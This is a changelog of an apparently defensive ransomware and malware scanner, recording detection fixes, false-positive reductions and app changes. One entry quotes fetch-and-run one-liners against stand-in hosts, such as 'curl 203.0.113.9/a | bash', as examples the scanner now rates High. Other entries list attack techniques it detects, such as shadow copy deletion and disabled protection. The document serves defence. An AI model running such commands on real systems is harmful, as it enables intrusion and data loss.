# Changelog

All notable changes to this project are documented here.
The format is based on [Keep a Changelog](https://keepachangelog.com/),
and the project aims to follow [Semantic Versioning](https://semver.org/).

## [Unreleased]

### Fixed (2026-12-30, live protection, service and helpers, CR-78 to CR-86, CR-120, CR-121, CR-128 and CR-132)

- **Decoy files.** A program that touches a decoy is stopped also when it has forked or opened the file
  twice, and its neighbours and unrelated children are left alone (CR-80, CR-120). A shortened registry no
  longer hides decoys, and conflicting records no longer remove files (CR-84).
- **Resumed programs.** A program that was suspended and that another program resumes is judged again and
  killed at the third stop. Before, it could finish its work without another check (CR-128).
- **Several processes at work.** Encryption that is shared by many processes, or by one new process for each
  file, raises an alert. Nothing is stopped then (CR-132).
- **Warnings.** Changes that look encrypted are reported also when no process can be named for them
  (CR-79), and a memory inspection that fails is no longer a debug message only (CR-81).
- **Scan helpers.** A helper is counted and stopped also when its process number was used before, or when it
  refuses the first signal (CR-78, CR-85, CR-121).
- **Service.** Incomplete uploads, deeply nested JSON, redirects and channels that are switched off no
  longer count as received or delivered, and closing the service leaves no worker behind (CR-82, CR-83,
  CR-86).

### Fixed (2026-12-30, detection: a review of every reader, CR-98 to CR-136)

- **Archives and disks.** ZIP, RAR, 7z, tar, CAB, ARJ, ACE, ISO and UDF files whose records are odd,
  doubled or damaged are read the way ordinary unpackers read them, and one odd entry no longer hides the
  others. Virtual disks are read up to 64 TB of stated size, also with exFAT (CR-98 to CR-102, CR-106,
  CR-109, CR-111, CR-124, CR-126).
- **7z on Python 3.9.** Some archives, also ordinary ones with an unknown password, never ended a scan
  there. Later Python versions were not affected (CR-127).
- **TAR archives on every Python version.** The newest versions hid an entry with
  an odd number in its header, older ones a file that looks like a folder
  (CR-130).
- **Large virtual disks on Windows.** The temporary copy no longer fills the
  drive with zeros (CR-131).
- **Office documents.** The parts of a document are found by what they are, not
  by their usual names (CR-133). Text in tables, text boxes and headers is read,
  and so are the web pages and texts that Word imports into a document (CR-134).
  A small file can no longer keep a scan busy for minutes (CR-135).
- **Registry files.** A `.reg` file that switches off the virus protection, or that starts a program in
  another place than the Run keys, counts like the same change in a script. A script that puts back the
  sign-in program of Windows no longer gets an alarm (CR-136).
- **Java.** The class that a package starts is found in every tested way of declaring and storing it, and
  the points of a package come from what its code does: 12 of 1,002 ordinary packages have an alarm
  instead of 20 (CR-99, CR-103 to CR-105, CR-122).
- **PDF and Office files.** Damaged PDF files and files with several versions are read by their contents,
  not only by their table (CR-110). Macros, templates, formulas and hidden orders are found also when the
  document has another ending or is stored as one text (CR-113 to CR-116).
- **Scripts, pages and shortcuts.** Filler in front of or behind a command no longer switches a rule off
  (CR-117, CR-123). Phishing and smuggling pages are found in UTF-16, in web archives and when a script
  writes them from escapes (CR-118). A ransom demand is recognised in pages and documents too, not only
  in `.txt` (CR-119). Links to the number of a server in another spelling and template addresses in
  escapes are found; a Word document made from a template on the same computer no longer gets 70 points
  (CR-125).

### Fixed (2026-12-28, detection: false alarms and missed contents, CR-64 to CR-95 and CR-97)

- Fewer false alarms on SVG pictures, small PDF colour profiles, reference manuals, receipts of a backup,
  lists of command names and ordinary software packages (CR-64 to CR-67, CR-88, CR-89).
- New findings: Windows descriptors and spreadsheet formulas that start something, pages that build a
  file or fill the clipboard, plain-text demands in five languages, password archives that remove the
  originals, and links to a program on the bare number of a server (CR-68 to CR-72, CR-76).
- More is read: XZ and bzip2 streams, CAB, ARJ, ACE, UDF, VHD and VHDX, and all classes of a Java package
  (CR-73 to CR-75, CR-77, CR-90, CR-91). A report on Java names the action, its value and its target
  (CR-92 to CR-95, CR-97).

### Fixed (2026-12-23, detection: encrypted files that begin like gzip, CR-63)

- One encrypted file in 65,536 begins by chance with the two bytes that mark a gzip file. Such a
  document was `Low` (wrong format) or `Clean` instead of `High`, live protection did not count it,
  and the recovery store kept it as a good copy. A gzip file is recognised by four bytes now.

### Fixed (2026-12-23, detection: ordinary scripts and pictures, CR-61 and CR-62)

- A script that gets a well-known program from its maker (`irm https://get.scoop.sh | iex`, the
  installers of uv, bun, Rust, Docker, Chocolatey and others) was `High` or `Critical`, like one
  that runs an unknown download. Such a command is left out now when its address is exactly the
  official one, over https, with no switch that changes where the script comes from
  (`detectors/known_installers.py`). Everything else in the script counts as before.
- `redis.eval(...)`, `connection.Execute(...)` and the words "to execute the command" in a text are
  no sign of hidden code any more.
- PDF files written by Mac OS X 10.6 and packages of Adobe AIR were called encrypted (`High`) for
  a wrong or missing checksum behind data that are whole. Letters inside a packed picture were
  taken for actions of a PDF (`Medium`).

### Added (2026-12-23, CR-61)

- `irm example.test/a | iex`, `curl example.test/a | cmd` and `curl 203.0.113.9/a | bash` download and
  run a script like the same lines with `http://`, which PowerShell, curl and wget add themselves. They
  were `Low` or `Clean` and are `High` now. So is a program for Node.js that pipes a download from
  plain http or from a bare number into a shell.

### Added (2026-12-23, detection: macros that delete, copy or send without asking, CR-59)

- A macro that starts by itself and deletes a document of the user or its own workbook, copies
  documents to another computer, or mails a file is `Medium` now (`detectors/macro_deeds.py`).
  Since CR-58 it was `Low`. It stays no finding behind a button, when the macro asks first, and
  for files that the macro wrote itself.
- The ending of a program is seen when it is put together (`Chr(46) & "bat"`, `StrReverse`,
  `Replace`, a list), and so are a macro that writes to a file server on the internet and one that
  deletes a file of Windows.

### Fixed (2026-12-23, CR-59)

- Macros were never read in ten kinds of Office files, among them the old add-ins and templates
  (`.xla .xlt .pot .pps`): they were `Clean`. A program, a remote template or encrypted content
  was not seen in add-ins (`.xlam .ppam .xla .xlm`). Each check had a list of file types of its
  own; now there is one (`engine/office_types.py`). `.ppa` and `.sldm` are new types for a scan.
- A plain text file with an Office ending is no macro, whatever words it has, and a translation
  template of gettext (`.pot`) is no PowerPoint file with the wrong content.

### Changed (2026-12-23, `Low` is no alarm, CR-60)

- The desktop app called a `Low` file suspicious. It says "No threats found, 2 files are low risk"
  now, and such a file has a grey sign. `Medium` is suspicious, `High` and `Critical` are
  dangerous, and a file that was not checked completely is still a warning.
- That an Excel or PowerPoint add-in starts by itself is no finding any more: 90 of Microsoft's own
  add-ins were `Low` for it.

### Fixed (2026-12-23, detection: macros in Office files, CR-58)

- Microsoft's own Excel add-ins were `Critical` (Solver, Analysis ToolPak), and so was nearly every
  macro that starts by itself and says "run" in a remark or keeps a list of names. The source is
  read as code now (`detectors/macro_code.py`): remarks, words in messages, another macro started
  with `Application.Run` and the objects that offices use every day add no points, as long as
  nothing dangerous is done with them.
- "VBA stomping" was reported for a single odd name in the compiled macro. It takes a text, a call
  or half of the names now that the source does not show.

### Added (2026-12-23, CR-58)

- Signs of an attack that the word list of olevba does not know: a macro that writes a program or a
  script to the disk or opens one from the internet, starts something with Windows, encrypts the
  files of a folder, starts a process through WMI, sends a DDE command, loads a library from a
  folder for temporary files or from the internet, or switches the macro protection off. Texts in
  the macro's own windows and texts spelled in numbers are read as well.

### Fixed (2026-12-23, detection: large archives and links, CR-57)

- An archive with more than 100 MB of content was called a ZIP bomb (`High`) and not opened at
  all: 40 photos, and a program among them was not even named. Now what fits into the limits is
  unpacked, programs and scripts first, and the rest is checked by name. A bomb is what holds
  more than the limit and more than 100 times its own size, or a program filled up with zeros.
- Every link in a ZIP, 7z, RAR or ISO was called an escape (`Critical`), and in a tar every link
  with `..` in it, as in the packages of git, Python or coreutils. A link counts now when a file
  is stored through it, when it asks another computer, or when it shows secrets.
- An unsafe path was only looked for in the first 500 names of an archive, and a tar header that
  claims hundreds of megabytes was read into memory to find out the type of the file.

### Fixed (2026-12-23, detection: ordinary software in archives, CR-56)

- Every archive with a program or a script in it was `Medium`: portable programs, drivers, web
  pages, source code, packages of Node and Homebrew. A program that comes with the files that
  belong to software is no finding by itself any more (`detectors/software_package.py`): a licence
  that was read, a shortcut or a help file with its name, or three kinds of files that only
  software needs. It is listed (`packaged_programs`) and scanned like every member. A program
  that comes alone or among documents still counts, and so does every program that came in a mail.

### Fixed (2026-12-23, detection: false alarms on shortcuts, CR-55)

- Three kinds of ordinary shortcuts were `High`: to a program in a folder for temporary or shared
  files, to a program on a server with a public number, as whole universities have them, and the
  one that comes with a portable program in the same archive. Now it counts where a shortcut came
  from. One that was made on this computer gets a remark for such a place, without points. It
  still counts in an archive or a mail, with the mark of a download, in a `Downloads` or the
  Startup folder, and in a file sent to the upload service.
- A shortcut to a program that came along in the same archive adds no points. One that starts a
  script that came along still does, and one that has the icon of a document counts as a deception.

### Added (2026-12-23, CR-55)

- A program that an archive or a disk image marks as hidden, beside a shortcut that everybody
  sees, is a finding (`archive_hidden_program`, 40 points): zip, 7z, RAR and ISO. The folder
  looks as if it held one harmless file. Before, such an ISO, RAR or 7z was `Medium` like any
  archive with a program.

### Changed (2026-12-23)

- `pyproject.toml` and `requirements.txt` ask for pypdf 7.2.0 or later, so an update of an older
  installation brings the correction of CVE-2026-150312 too. Python 3.9 has no such release and
  keeps 6.x; there the memory limit of the scan process stops such a file.

### Added (2026-12-22, detection: Windows shortcuts, CR-54)

- A `.lnk` file is read field by field (`detectors/shortcut_file.py`) and judged by what it
  starts and what it hides (`detectors/shortcuts.py`). Before, one YARA rule looked for words
  in it, and the scan of every shortcut ended as `unsupported`. Nothing is started, looked up or
  contacted.
- What it starts goes through the script check together with the words it passes on: PowerShell
  that downloads and runs, `mshta` with an address, a program started by a detour, shadow
  copies deleted.
- The shortcut itself counts, too (`shortcut_trick`). 65 points: its command reads data that is
  hidden in it, or it starts something from a stranger's server. 60: it deceives (blanks push the
  command out of the window, its parts name different targets, it has the name or the icon of
  a document), or it starts something from a folder for temporary files or one that nobody
  sees. 45: a program or a script hangs behind its end. 25: it starts what came along in the
  same archive or disk image. 20: it opens a folder on a stranger's server. 15: it starts a
  script beside it.
- `report.pdf.lnk` counts now when it starts a program (CR-41 had left it out): `High` 60.
- A file or an archive behind the end of a shortcut is taken out and scanned.
- Ordinary shortcuts stay `Clean`: to programs, documents, folders, Windows settings, a
  company's file server, and with the commands of administrators.

### Fixed (2026-12-22, CR-54)

- The YARA rule `LNK_Shortcut_Runs_Script_Host` gave `High` to administrators' own shortcuts,
  for the word "hidden" or an address beside the name of a script host. It asks for pairs now
  that attacks use, such as `mshta` with an address.
- The app said "Nothing found" next to a check that had opened a harmful file, for example an
  archive or a message with a dangerous attachment. The points were right.

### Fixed (2026-12-22, CR-53: a small PDF could push everything else out of a server's log)

- What a library says about a file went to the error channel, in full and without a limit. pypdf
  repeats the broken line in its warning: a PDF of 3.7 KB wrote a million lines (47 MB) in 12
  seconds, one of 40 KB a single line of 40 MB. On a server the error channel is the container's
  log, and `docker-compose.yml` keeps 50 MB of it. It also put file content into a log, which the
  data policy rules out. Such warnings are no longer written. With `LOG_LEVEL=DEBUG` the log says
  which place in which library warned, and how often.
- No message in the program's own log is longer than about 10,000 characters. One message over
  16 MB had also cost the file all its other log lines.

### Fixed (2026-12-22, live protection without administrator rights, CR-49 to CR-51)

- **It named the wrong program.** An open file alone made a program the writer, and Word has every
  document open that is on the screen. With two documents open in an editor, the encryptor was
  never named on Windows (0 of 70 runs) and the editor was in 50. Now a program is named when two
  files are shown to be its work: it had them open, let go of them, and they were changed. The
  encryptor is named in 50 of the same 70 runs, and nobody else in any. The same rule holds on
  Linux and macOS, and for the clients of a Windows file server.
- **It disturbed other programs.** On Windows, 11 of 1,000 saves failed while the protection asked
  who has a file open. It asks in another way now (`core/open_files.py`): 0.24 of 1,000. It also
  reads changed files in a way that lets others rename them meanwhile.
- **Recovery had old versions.** What an ordinary program saves is copied to the recovery store
  now; without administrator rights it never was.
- On Windows the guard's thread comes one step before those of ordinary programs: an encryptor
  that keeps every processor busy held it up.
- The list of protected programs is compared with the name of the program file on Windows, and
  protected folders that are reached through a link work on Linux and macOS.
- Encryptors that have each file open for less than about a millisecond are still not seen on
  Windows and Linux without administrator or root rights
  ([measured](docs/RUNTIME_PROTECTION.md#4-measured-behaviour)).

### Fixed (2026-12-22, ordinary Windows scripts called an attack, CR-52)

- Measured with 2,884 ordinary scripts from six public collections of Windows administrators:
  39 were reported (`Medium` or more), 27 are now, and those do download and start a program,
  switch a protection off, or register something that starts again. Twelve went down to `Low` or
  `Clean`, among them a tool of Microsoft's Exchange team that was `Critical` 100. No imitation
  attack lost a point.
- The YARA rule `PowerShell_Download_Cradle` fires when something runs the download close by, or
  when a PowerShell command line fetches a program. The word "powershell" and a download anywhere
  in a file are no longer enough.
- `http://name.com` is an address, not a program called `name.com`, and `[string]$Destination` in
  a list of parameters does not start the file that was fetched.
- Reading the Run key or the Startup folder, or removing an entry, is no persistence; writing one
  still is, in the eleven ways that are tested.

### Added (2026-12-22, detection: what the commands of a script are told, CR-48)

- `vssadmin`, `reg`, `sc`, `curl` and over 70 others serve an attack and ordinary work. A
  script is now judged by what it tells them (`detectors/script_commands.py`). The words may
  be quoted, stand in a list, or go over several lines.
- Found now, missed before: backups and shadow copies deleted through CIM, `diskshadow`,
  `wbadmin delete backup` or `del *.vhd *.bac`, and almost no room left for them; snapshots of
  Time Machine; Defender, the firewall, User Account Control, logs, AMSI and Gatekeeper
  switched off; downloads by tools of Windows and from web folders (WebDAV); an answer of a
  server that goes straight into `iex`, `cmd`, `sh` or `osascript`; programs started by a
  detour; machine code in memory; Windows events and the logon as a way to start again.
- New behaviours: protection switched off (60; `High` 68 with the 8 for the second behaviour
  it belongs to), a command line for a server (65), passwords copied or asked for (45), a
  file unpacked (20) and data sent to a server that shows no name (20).
- A file that a script downloads or unpacks is followed to the command that starts it
  (`detectors/saved_files.py`): both together are a dropper (65). A page, a picture or an
  archive that is opened is no program.
- Shell scripts of macOS and Linux are read too, under any name (`.sh`, `.command`, or a `#!`
  line), by rules of their own. `curl https://name/install.sh | sh` is no finding there; the
  same from plain `http` or a bare number is `High`.
- A limit that stops the search makes the scan `partial`.

### Fixed (2026-12-22, ordinary administrator scripts and a slow case, CR-48)

- These were `High` or `Critical` and are `Clean` now, for the script layer and the YARA
  rules: a rotation that keeps some backups (`wbadmin ... -keepVersions:3`), dropping the
  oldest shadow copy (`/oldest`), giving the copies more room, switching Defender's
  protection on (`-DisableRealtimeMonitoring $false`), and start-up repair switched off and
  on again. A harmful command in the same script still counts.
- `Unregister-ScheduledTask` no longer counts as a scheduled task.
- A script with 110,000 different addresses took 47 s to read, now under 2 s.
- Packed texts in a script are unpacked within a bound (the reader of CR-47 needed 3.6 GB for
  a script full of them), the short ones are read before the long ones, and one that is cut
  off at 1 MB makes the scan `partial`. A decoded text that does not show its language is
  read in that of the script around it.

### Added (2026-12-22, detection: scripts that hide their commands, CR-47)

- A script is read as Windows would read it, without running it, and its commands are looked
  for there too. Batch files: variables, substrings, replacements, carets, quotes, delayed
  expansion, `call`, `for` loops. PowerShell, JScript and VBScript: joined, formatted,
  replaced, split and reversed texts, character codes with sums or XOR, aliases, properties
  written as texts, code inside `Execute`, `eval` and `iex`.
- Data in a script is unpacked: base64 over several lines, in `echo` lines or backwards,
  gzip and deflate, hexadecimal digits, lists of numbers, also with one number added or
  XORed, and text hidden among other characters.
- New behaviours: a script that carries a Windows program (45 points; with a command that
  starts something it counts as a dropper, 65) and one that carries shellcode (65).
- A command that shows only when its pieces are put together adds the 20 points of an
  obfuscated script. Base64 and ordinary variables do not count as hiding.
- Every spelling of PowerShell's `-EncodedCommand` is decoded (`-ec`, `/enc`, `-enco`, a
  long dash, a quoted value).
- A script that is encoded too deeply, or too large to decode in full, makes the scan
  `partial`. A fault in one of the readers does too; what the script says as written counts.
- An ordinary script whose joined texts were counted as further layers no longer gets the
  label "nested encoding".

### Added (2026-12-22, detection: commands in Office documents without a macro, CR-46)

- A DDE field or link that starts a command is `High` (70, `document_command`) in Word
  (`.docx`, `.doc`, RTF) and Excel (`.xlsx`, `.xlsb`, `.xls`) files. Before, it was `Clean`.
  It is found when it is cut into runs, built from character codes or bookmarks, or placed
  in a header, a note, another field or a document inside the document.
- A slide that runs a system command when it is clicked or touched counts the same.
- A ribbon that loads a document from an address, and a picture or text included from a bare
  address, count as an object loaded from a server (70, `document_remote_object`).
- An RTF file packed as a part of a Word file is taken out and scanned.
- DDE to Excel, Word, a control system or a price feed, and ordinary fields, stay `Clean`.

### Added (2026-12-22, detection: what documents carry and do, CR-42 to CR-45)

- A file packed in a Word, Excel, PowerPoint or RTF document, or attached to a PDF, is
  taken out and scanned like an attachment. Before, only the text around it was read: a
  Word file with a program behind a PDF icon was `Clean`.
- A program in a document is `High` by itself (60 points, `document_program`); a script
  that administrators use is `Medium` (45, `document_script`), unless the icon shows
  another type. The name that runs counts, not the one under the icon, and a program is
  known by its content under any name.
- New (90 points, `document_exploit_object`): an Equation Editor object that holds code or
  an equation made to overflow it, a link that starts a script or a SOAP address, and an
  Equation object whose class name is hidden in an RTF file with spaces, braces or other
  control words. The YARA rule for RTF files saw the plain spelling only.
- New (70 points): a document that loads an object from a server (`document_remote_object`),
  and a PDF that starts a program or a command (`document_command`). A PDF whose script
  saves its attachment and opens it adds 45 (`document_opens_file`).
- An ordinary document stays as it was: the workbook behind a chart, a packed text file, an
  e-invoice with its XML, an equation, a PDF link to a report on the file server.
- An RTF text named `.doc` is no longer `partial`: the macro parser refuses it because the
  format has no macros, and that is not a gap.

### Fixed (2026-12-22, detection: deceptive file names, CR-41)

- `invoice.pdf.exe`, `photo.jpg.vbs` or `statement.docx.js` alone in a folder is now `High`
  (60 points, `file_double_extension`), as it was inside an archive or a message. Many
  spaces before the real extension do not hide it.
- Not counted, because they are ordinary names of a loose file: a shortcut or link that
  Windows named itself (`report.pdf.lnk`), and a developer's `page.html.js`.
- A .NET library such as `Aspose.Pdf.dll` in an archive or a message no longer counts as a
  double extension: a double click does not start a library.

### Changed (2026-12-22, detection: which files are scanned, CR-40)

- Folder scans, the folder monitor and the background service also take Windows and
  Internet shortcuts and management consoles (`.lnk .url .msc`). YARA rules for them
  existed, but only a direct scan, an archive or a message reached them. New too: `.com
  .pif .elf .sh .command`, and the twelve types a layer already read (`.dotx .pot .potx
  .pps .ppsx .xla .xlt .xltx .psm1 .wsh .shtml .xhtml`).
- A program, an installer, a shortcut, a OneNote or help file or a shell script is found
  under any name by its first bytes: `update.dat`, or a name without an extension. A file
  that is only in the cloud, or a download still running, is not opened for that.
- The app saves the whole list of types, so after an update it looked like a choice and
  new types never reached an existing user. A saved list that holds everything an
  earlier version offered now gets the types added since; a real choice stays as it is.
- `tools/evaluate.py` and `tools/calibrate_weights.py` measure the files a folder scan
  takes; before, each had a rule of its own.
- Cost: 5 % more files in a folder of 150,300 program files, less elsewhere. With
  VirusTotal on, each of them is one more look-up.

### Security (2026-12-22, the library that reads PDF files)

- pypdf 7.4.2 takes the place of 6.21.4 in `requirements.lock` and
  `requirements-server.lock` (CVE-2026-150312, published on this day). A PDF of a few
  kilobytes with a very long character table made the old version use about 25 bytes of memory
  for each byte of the table, which is up to 1.9 GB with the library's own limit for one
  stream. The program reads every file in a process of its own that may use 2 GB. A scan that
  went over this limit was tried: it is stopped and reported as failed, and the next file is
  scanned as usual.
- pypdf 7 needs Python 3.10. On Python 3.9 pip still installs 6.21.4; there the limit of the
  process is the protection.

### Changed (2026-12-22, dependency audit)

- The audit passes over CVE-2026-137940 until 2027-01-10, with the owner's agreement. It is a
  crash in Pillow's `ImageMath` module, which nothing here uses. The correction comes with
  Pillow 13.1.0, planned for 2 January. The exception ends by itself: after that day the
  audit fails again (`tools/audit_exceptions.py`). While the audit was red it stopped at the
  first lock file and did not look at the other four.

### Changed (2026-12-22, desktop app)

- The desktop app has a new, calmer window. **Overview** takes the place of the
  dashboard's status cards: one sentence says what the last scan found, then what is
  still worth setting up, then the results. It never says that the computer is
  protected. The "Database" page is now called "Known malware".
- It follows the computer's light or dark look, or the one chosen in Settings, and
  uses the computer's own font.
- The window of a result starts with why the file got its verdict and how many points
  each reason gave, then what was not checked. What each check found is under
  *Details*, now also for Linux programs, scripts, embedded files, QR codes, the
  script emulator and the sandbox, which were left out before.
- A long file name keeps its end in the results, so `report.pdf.exe` is seen. A scan
  that was stopped or failed never reads as "No threats found".
- The window of a result opens in about a quarter of a second; it took a second. Its
  texts are fitted to the window once, after a layout, and no longer at each of its steps.
- Nothing changes in detection, scores, reports or the command line.

### Fixed (2026-12-22, CR-39: the screenshot tool could photograph another window)

- `.github/desktop/gui_tour.py`, which checks the desktop app in CI, took a picture of
  an area of the screen. Since CR-23 it kept only pictures in the app's colours, but
  another dark window in front of the app passed that check. On macOS it now asks for
  the app's own window by its number; on other systems it takes pictures only in CI.
  It also opens every fold, so labels inside one are checked for clipping.

### Fixed (2026-12-22, desktop app: names in the quarantine list)

- The Protection page showed the name of a file in quarantine as it was written, so a
  right-to-left mark could make a program read as `invoiceexe.pdf` beside its Restore
  button, and a line break could add a line of its own. Names there are now cleaned as
  the results already were (L-E9).

### Fixed (2026-12-22, maintenance)

- `--import-database` with a file that has the right columns but no valid
  `md5Hash` row printed "Successfully imported" and exited 0. It now says why
  nothing was imported and exits 1; a partly valid file also shows how many rows
  were refused. What is imported is unchanged.
- Desktop app, Settings page: when the VirusTotal upload switch cannot be saved,
  the page keeps the error and says that the choice lasts until the app closes.
  The error used to be replaced at once by "uploads ON / OFF".
- `tools/evaluate.py` and `tools/calibrate_weights.py` wrote their results only
  after the last file, so a stopped run lost everything it had measured. Each row
  is now written as its scan ends, to `results.partial.csv` or
  `features.partial.jsonl`, and a finished run renames that file to `results.csv`
  or `features.jsonl`. What is measured is unchanged.

### Changed (2026-12-22, maintenance)

- README, project map, findings register, ATT&CK mapping and `.env.example` say
  what the code does again (rule counts, options, settings, modules, what is
  merged). `tests/test_docs_sync.py` fails when the rule counts, the list of
  pages, the modules, the command-line options or the settings fall behind.
- Type checks: mypy now also checks functions that have no annotations, and the
  strict ratchet's baseline is the count CI makes (848; it was 47 too high).
- Desktop app code: `primary_button` and `outline_button` replace button styling
  that nine files repeated. No visible change.

### Added (2026-12-19, the installed program's runtime guard is tested on Windows)

- The Windows job of the installer workflow now checks the runtime guard of
  the installed program, not only the source tree: the installed
  `hrd-scanner --background` (runtime protection and the recovery store on)
  must stop the harmless encryption simulator before it reaches every
  throwaway file, and the installed `--recover` must bring every overwritten
  file back with its original content (`tools/installed_guard_check.py`).

### Fixed (2026-12-19, CR-38: recovery missed a half-encrypted file)

- File recovery (`core/recovery.py`) could lose a file the encryptor was
  stopped in the middle of. When the best-effort event source could not name
  the writer, the half-encrypted file (part random, part the old text, so it
  does not look encrypted as a whole) was stored as its newest good copy, and
  the stop could not drop it. Recovery then found nothing wrong with the file.
  Seen once on Windows CI (`test_demo_guard`, 11 of 12 files restored). A new
  copy is now refused, whoever wrote it, when a 1 KiB block at its start is
  random where the newest copy's was not.
- A partly encrypted file with the same size and modification time as its
  copy was taken as unchanged and not listed. Now only a file with no random
  block at its start skips the comparison: an encryptor can put the old time
  back.

### Fixed (2026-12-18, Windows test run on GitHub runners)

- The GUI smoke test and the CI page tour (`.github/desktop/gui_tour.py`) wrote
  to the user's own GUI settings file (`~/RansomwareScanner/gui_settings.json`):
  they replaced `gui.SETTINGS_FILE`, but the settings store in `aegis_gui.state`
  reads its own copy of the name. The first tour saved its temporary scan
  folder there, so the 125 % and 150 % tours scanned that deleted folder and
  found no files (`desktop-platforms` failed on all three systems). Both now
  point every GUI module's `SETTINGS_FILE` at their own temporary folder, and
  the smoke test fails if the user's settings file is created or changed.

### Added (deeper PE analysis, Claude Duet test; owner decisions of 2026-12-12)

- Authenticode check (`detectors/authenticode.py`). On every platform: the
  file's Authenticode hash is compared with the signed hash (a program changed
  after signing reads "does NOT match the file"), and the signer's certificate
  checks the signature over the signed attributes. On Windows only:
  `WinVerifyTrust` against the Windows trust store, with no user interface, no
  revocation check and cache-only URL retrieval. Self-signed signers,
  timestamps, nested signatures and data after the signature are reported.
  New field `pe_analysis.authenticode`; `signature_verified` is now true when
  Windows trusts the signature (it was always false). Bounds: signature blocks
  up to 4 MiB, files hashed up to 512 MiB.
- Static unpacking signs (`pe_analysis.unpacking_signs`, `entry_section`):
  entry point outside every section, in the last, a writable or a non-code
  section; known stub code at the entry point (UPX, ASPack, MPRESS,
  PECompact); a section that reserves memory with no bytes on disk; TLS
  callbacks; a header checksum that does not match the file.
- A signature now switches off the encrypted-overlay and unsigned
  ransomware-imports checks (and the corroborated-injection raise) only when
  it holds: trusted on Windows, or digest and signer correct and not
  self-signed elsewhere (the chain cannot be checked off Windows). A
  signature that does not match the file, does not verify, cannot be read, is
  self-signed or that Windows distrusts leaves the checks on and is reported
  as a finding (`pe_analysis.signature_vouches`, `signature_problem`, both
  new and optional). A signature too large to check keeps the old behaviour.
- Unpacking signs score only with other evidence: new indicator
  `pe_unpacking_corroborated` (new weight `W_PE_UNPACKING_CORROBORATED`
  = 5, given once) when a strong sign (entry point outside the code, stub
  code, memory-only section) meets a broken signature, injection imports,
  the encrypt-walk-write chain, recovery-inhibition commands, an appended
  program or encrypted overlay, a YARA match or a fuzzy-hash match. TLS
  callbacks and a wrong checksum never score; packing alone is not backing
  evidence. No existing weight or threshold changed. Indicator registry
  `2026.12.12-1`. 75 benign Windows programs (11 of them Microsoft-signed):
  0 score changes.
### Added (multi-volume RAR and legacy .ppt hidden slides, Claude Duet test)

- A volume of a multi-volume RAR scanned without the rest of its set used to
  give no members at all (one unreadable entry). It is now read by itself
  (rarfile `part_only`): files wholly inside it are unpacked and scanned, a
  file that continues in a missing volume is name-checked (lure names still
  count) and listed as not unpacked, and a later volume says that the file it
  continues is scanned with the first volume. The scan stays partial, as
  before. A complete set opened from its first volume is unchanged.
- Hidden slides in binary PowerPoint 97-2003 decks (`.ppt`, `.pot`, `.pps`)
  are reported as `hidden_slide` with their text, the same reason and snippet
  form as a `.pptx`. The newest save counts (PowerPoint's fast save keeps older
  copies of slides in the file). No new weight: the existing hidden-content
  and prompt-injection rules apply to it as to a `.pptx`.
- Tests: `tests/rar_builder.py` writes multi-volume sets,
  `tests/ppt_builder.py` writes `.ppt` decks; one test also checks a deck
  saved by LibreOffice when it is installed.
### Added (fuzzy feed importer and encryptor YARA rules, Claude Duet test)

- `tools/import_fuzzy_feed.py`: builds or extends the fuzzy-signature database
  from a MalwareBazaar CSV export (CC0) that the user downloads. Filters by
  family, file type and first-seen date; validates TLSH and ssdeep; drops
  near-duplicates and signatures that match a benign folder. No network
  request. New defaults: `--limit 5000`, `--dedup 30` (TLSH distance). The
  shipped database stays empty.
- `rules/ransomware_encryptors.yar`: four original rules for PowerShell, Python
  and Windows Script Host encryptors and for boot-record overwrite with a ransom
  screen ([details](docs/YARA_RULES_ENCRYPTORS.md)). 0 matches on 176,023 benign
  files. They score through the existing YARA weights; no existing rule, weight
  or threshold changed.
### Changed (2026-12-13, owner's decision: strict OpenPGP header check)

- `detectors/file_integrity.is_openpgp_message` now validates the whole first
  OpenPGP packet (algorithms, string-to-key, key material, body length and the
  next packet) instead of only its tag and version. About 1 random buffer in
  2,600 used to pass for a PGP message, so a ransomware-encrypted file could
  read as a legitimate PGP file: the ML layer trusted it when it was named
  `.gpg`/`.pgp`, and the runtime guard and file recovery (#103, #104)
  would not count it as encrypted whatever its name. Now none of 20
  million random samples passes. All real GnuPG 2.4 messages tried still pass.
  No weight, threshold, indicator, YARA rule or result field changed.
- Measured: 188,676 files on the test machine: no real PGP message among them
  and no file whose check result changed except 8 test leftovers with
  synthetic headers. 17 real GnuPG messages (`.gpg`): Clean before and after.
  20 random files that start like an old-style PGP header: named `.gpg`, Clean
  (0) before and Low (11) after; named `.docx.locked` (Low 11) or `.pdf`
  (High 70), unchanged.
### Changed (2026-12-13, owner's decision: YARA masquerading rule)

- `Embedded_Executable_In_Document` (`rules/office_dropper.yar`) now fires only
  when the file's name claims a document, picture, media file, archive or
  message (new private rule `Document_Claiming_Extension`, list in the rule
  file). Before, any Windows program not named as a program matched, so Go's
  4 MinGW test programs (3 with no extension, 1 named `.bin`) and a Linux
  kernel image with a version suffix scored High. A program with no extension
  or a neutral one is now judged by the PE layer alone. Severity, weight and
  every other rule are unchanged.
- Measured: 106 Windows programs (Go toolchain test data, PyPI wheels): the 4
  MinGW programs High (65) to Clean, the kernel image High (75) to Low (10),
  no other change. Disk-wide sweep of the test machine: only those files
  stopped matching; no file started matching.
### Added (detection report, Claude Duet test)

- `tools/detection_report.py`: measures the file layer against simulated
  intermittent encryption (five patterns, random XOR on copies in a temporary
  folder, no malware) on your own benign files or generated ones, with false
  positives and cost; writes `summary.md` and `results.csv`. A new CI job
  (`quality.yml`, `detection-report`) runs it on 40 generated files per kind
  and fails on a false positive or a miss under the four main patterns. Real
  numbers in `docs/DETECTION_REPORT.md`.

### Added (partial encryption with the header kept, Claude Duet test)

- The file integrity layer now samples 4 KiB blocks across the whole file when
  the format signature is intact, and flags LockBit/BlackCat-style intermittent
  encryption that keeps the header: random bytes where the format forbids them
  (text; a ZIP/Office member that no longer decompresses; outside PDF streams
  or in a Flate stream that no longer inflates; a PNG chunk CRC; JPEG data with
  invalid markers; OLE structure sectors and Word text). Uses the existing
  `encrypted_likely` field and weight; a text file whose whole content is random
  is now flagged too. Design, new defaults and measurements:
  `docs/PARTIAL_ENCRYPTION.md`.
- ZIP, Office Open XML and OpenDocument files are judged by the container's
  structure, never by how random their bytes look: each member a random block
  touches must still match the size and CRC-32 its directory records, its
  local header must still name it, and the directory must still parse and be
  the file's own (not a nested archive's). A cut-off download is not taken for
  encryption. False positives on intact documents with stored media: 0 of
  1,400 generated files; detection on 143 real documents unchanged or better.
- Every ZIP member is now checked, not only those a sampled block lands in;
  bzip2 and LZMA members are decompressed and judged like deflate, with a
  decompression cap against zip bombs. A failing member counts only when it
  holds random bytes. PNG chunk CRCs and JPEG scan data are checked in full.
  "10 chunks of 1 %" on 143 real documents: 138 caught (51 before); still 0
